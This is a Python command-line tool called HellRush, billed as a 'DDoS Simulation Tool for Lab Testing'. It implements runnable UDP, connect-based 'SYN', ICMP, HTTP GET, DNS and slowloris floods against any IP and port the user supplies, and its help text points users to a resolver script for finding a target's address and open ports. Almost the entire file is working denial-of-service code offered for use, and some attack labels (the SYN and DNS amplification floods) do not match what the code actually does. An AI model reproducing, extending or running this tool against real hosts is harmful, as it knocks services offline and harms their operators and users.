import socket
import random
import time
import threading
import argparse
import sys
import itertools

# Function to print colored banner
def print_banner():
    # ANSI escape codes for colors
    RED = "\033[91m"
    GREEN = "\033[92m"
    CYAN = "\033[96m"
    RESET = "\033[0m"
    hellrushlogo = f"""
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣤⣴⠞⠋⠁⣀⣠⣴⣶⣾⣿⣷⣦⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⠆
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣴⠟⢻⣧⣤⣴⣿⠿⠋⠁⣴⡿⠿⢿⣿⣿⣿⣷⣶⣶⣶⣶⡶⠶⠚⠁⠀⠀⣠⣾⠏⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣠⣴⣾⣿⣥⣤⣤⣭⣍⣁⡀⠀⠀⠘⣿⣇⠀⠀⠀⠈⠉⠉⠉⠉⠀⠀⠀⠀⢀⣠⣴⣿⠟⠁⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣤⡶⠟⠋⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠁⠀⠀⠘⢿⣷⣦⣄⣀⣀⣀⣀⣀⣤⣤⣶⣾⣿⡿⠛⠁⠀⠀⢀⡀
⠀⠀⠀⠀⠀⠀⠀⣠⡾⠛⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠙⠛⠛⠛⠛⠛⣩⣿⠿⠋⠁⠀⠀⣠⣶⠟⠋⠀
⠀⠀⠀⠀⠀⢠⡾⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⢄⠀⠀⠀⠀⣼⣿⠁⠀⠀⠀⢠⣾⡿⠃⠀⠀⠀
⠀⠀⠀⠀⣠⡟⡡⠂⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢧⠀⠀⠀⠸⣿⣄⠀⢀⣴⣿⣿⠁⠀⠀⠀⠀
⠀⠀⠀⢠⡟⡜⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⠀⠀⠀⠀⠀⢀⣤⠶⠒⠛⠛⠒⠲⢤⡀⠀⠘⣷⠀⠀⠀⠙⠻⠿⠿⢿⣿⠇⠀⠀⠀⠀⠀
⠀⣠⡶⠿⢇⣇⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⠇⠀⢀⡴⢪⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠙⢄⠀⢹⡄⠀⠀⠀⠀⠀⢀⣿⡟⠀⠀⠀⠀⠀⠀
⠀⠙⢷⣄⡀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣴⠿⣦⣤⡞⣰⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⡄⠀⡇⠀⠀⠀⢀⣠⣾⠟⢠⠀⠀⠀⠀⠀⠀
⠀⠀⠀⡟⣿⣆⢀⠀⠀⠀⠀⠀⣠⠾⠕⠉⢉⣉⠀⣿⡁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⠀⠃⠀⣠⣶⣿⠟⠋⢀⣾⠀⠀⠀⠀⠀⠀
⠀⠀⠀⢰⣿⣿⣯⣧⠠⠮⠴⠞⣁⣠⣴⣾⣿⣿⣷⡌⣿⠋⠉⠉⠉⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣾⡟⠉⠀⠀⣠⣾⡏⠀⠀⠀⠀⠀⠀
⠀⣠⠴⢾⣿⣿⣿⣿⠀⠳⣾⣿⣿⣿⣿⣿⣿⣿⣿⡇⠸⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⣿⣷⣤⣴⣾⣿⠟⠀⠀⠀⠀⠀⠀⠀
⢰⠁⠀⠀⠙⣿⣿⣧⠈⡆⢻⢿⣿⣿⣿⣿⣿⠿⠟⣃⣀⣀⣀⡀⠀⠀⠀⠀⠀⠀⠀⠀⢠⠂⣼⠀⢈⣩⣽⠿⠛⠁⠀⠀⠀⠀⠀⠀⠀⠀
⣞⠀⠀⠀⣠⣿⣿⡿⠀⢺⡀⢑⡈⠉⠉⠉⠀⠀⠀⠀⠀⠀⠈⠻⣦⡞⠀⠀⠀⠀⠀⢠⣮⣾⣿⠿⠛⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢻⣦⣄⣴⡿⡿⠷⣿⠠⣀⡨⠥⣞⣳⡄⠀⢀⡀⠀⠀⠀⠀⠀⣀⣿⣇⠀⠀⠀⣀⣴⣿⠟⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠉⢻⠇⠀⠀⠀⠈⠣⠀⠀⠀⠀⢀⡽⣷⣄⡈⠉⠉⠀⠀⣊⣽⣿⣿⣿⣿⣿⡿⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⣾⠀⠀⠀⠀⠀⠀⠀⠀⠀⡰⠉⡴⣫⣿⣿⣒⡢⢄⣠⡾⠋⠉⠉⠛⠋⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⢸⠛⣷⣤⢀⡄⢀⠇⣠⠂⣸⣡⣚⣼⠋⠁⠀⠉⠉⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠘⣾⡀⡏⠙⡗⠻⠟⢻⠚⢻⢹⠙⣇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠈⠓⠧⠴⣇⣴⣄⢼⣤⠟⠚⠛⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀       ⠀⠀{GREEN}Developed by @medjahdi{RESET}
                                 {GREEN}Github: https://github.com/medjahdi/HellRush{RESET}⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
"""
    banner = f"""
{RED}{hellrushlogo}{RESET}
"""
    print(banner)

def udp_flood(target_ip, target_port, packet_size, duration, stop_event):
    client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    bytes_data = random._urandom(packet_size)
    end_time = time.time() + duration
    while time.time() < end_time and not stop_event.is_set():
        client.sendto(bytes_data, (target_ip, target_port))

def syn_flood(target_ip, target_port, duration, stop_event):
    end_time = time.time() + duration
    while time.time() < end_time and not stop_event.is_set():
        try:
            client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            client.settimeout(0.5)
            client.connect((target_ip, target_port))
            client.send(b'X' * 1024)
            client.close()
        except Exception:
            pass

def icmp_flood(target_ip, duration, stop_event):
    try:
        client = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    except PermissionError:
        print("ICMP flood requires root privileges.")
        sys.exit(1)
    icmp_packet = b'\x08\x00\x7d\x0b\x00\x00\x00\x00'
    end_time = time.time() + duration
    while time.time() < end_time and not stop_event.is_set():
        client.sendto(icmp_packet, (target_ip, 0))

def http_flood(target_ip, target_port, duration, stop_event):
    end_time = time.time() + duration
    while time.time() < end_time and not stop_event.is_set():
        try:
            client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            client.settimeout(0.5)
            client.connect((target_ip, target_port))
            client.send(b'GET / HTTP/1.1\r\nHost: ' + target_ip.encode() + b'\r\nConnection: keep-alive\r\n\r\n')
            client.close()
        except Exception:
            pass

def dns_amplification(target_ip, duration, stop_event):
    client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    dns_request = b'\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
    end_time = time.time() + duration
    while time.time() < end_time and not stop_event.is_set():
        client.sendto(dns_request, (target_ip, 53))

def slowloris(target_ip, target_port, duration, stop_event):
    end_time = time.time() + duration
    try:
        client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        client.connect((target_ip, target_port))
        request = b'GET / HTTP/1.1\r\n'
        while time.time() < end_time and not stop_event.is_set():
            client.send(request)
            time.sleep(15)
        client.close()
    except Exception:
        pass

def launch_attack(attack_type, target_ip, target_port, packet_size, duration, stop_event):
    if attack_type == "udp":
        udp_flood(target_ip, target_port, packet_size, duration, stop_event)
    elif attack_type == "syn":
        syn_flood(target_ip, target_port, duration, stop_event)
    elif attack_type == "icmp":
        icmp_flood(target_ip, duration, stop_event)
    elif attack_type == "http":
        http_flood(target_ip, target_port, duration, stop_event)
    elif attack_type == "dns":
        dns_amplification(target_ip, duration, stop_event)
    elif attack_type == "slowloris":
        slowloris(target_ip, target_port, duration, stop_event)
    else:
        print("Unknown attack type!")

def animate_attack(duration, stop_event):
    spinner = itertools.cycle(['|', '/', '-', '\\'])
    start_time = time.time()
    while time.time() - start_time < duration and not stop_event.is_set():
        sys.stdout.write('\rAttacking... ' + next(spinner))
        sys.stdout.flush()
        time.sleep(0.1)
    sys.stdout.write('\rAttack finished.    \n')

def main():
    description_text = (
        "HellRush: DDoS Simulation Tool for Lab Testing\n\n"
        "Arguments:\n"
        "  -t, --target    Target IP address to attack (required)\n"
        "  -a, --attack    Attack type (required). Options:\n"
        "                  udp       - UDP Flood: sends random UDP packets to target port.\n"
        "                  syn       - SYN Flood: sends TCP SYN packets to exhaust resources.\n"
        "                  icmp      - ICMP Flood: sends ICMP echo requests (ping flood).\n"
        "                  http      - HTTP Flood: sends HTTP GET requests to web server.\n"
        "                  dns       - DNS Amplification: sends DNS queries to amplify traffic.\n"
        "                  slowloris - Slowloris: sends incomplete HTTP requests to exhaust connections.\n"
        "  -p, --port      Target port (default: 80)\n"
        "  -s, --size      Packet size in bytes or rate (default: 1024)\n"
        "  -d, --duration  Duration of attack in seconds (default: 30)\n"
        "\nNote: run: [ python resolver.py -d DOMAIN.COM ] to know the IP/Open ports for your target"
    )

    parser = argparse.ArgumentParser(description=description_text, formatter_class=argparse.RawTextHelpFormatter)
    parser.add_argument("-t", "--target", required=True, help="Target IP address")
    parser.add_argument("-a", "--attack", required=True, choices=["udp", "syn", "icmp", "http", "dns", "slowloris"], help="Attack type")
    parser.add_argument("-p", "--port", type=int, default=80, help="Target port (default 80)")
    parser.add_argument("-s", "--size", type=int, default=1024, help="Packet size or rate (default 1024 bytes)")
    parser.add_argument("-d", "--duration", type=int, default=30, help="Duration of attack in seconds (default 30)")

    args = parser.parse_args()

    print_banner()
    print(f"Starting {args.attack} attack on {args.target}:{args.port} for {args.duration} seconds...")

    stop_event = threading.Event()

    attack_thread = threading.Thread(target=launch_attack, args=(args.attack, args.target, args.port, args.size, args.duration, stop_event))
    animation_thread = threading.Thread(target=animate_attack, args=(args.duration, stop_event))

    attack_thread.start()
    animation_thread.start()

    attack_thread.join()
    stop_event.set()
    animation_thread.join()

if __name__ == "__main__":
    main()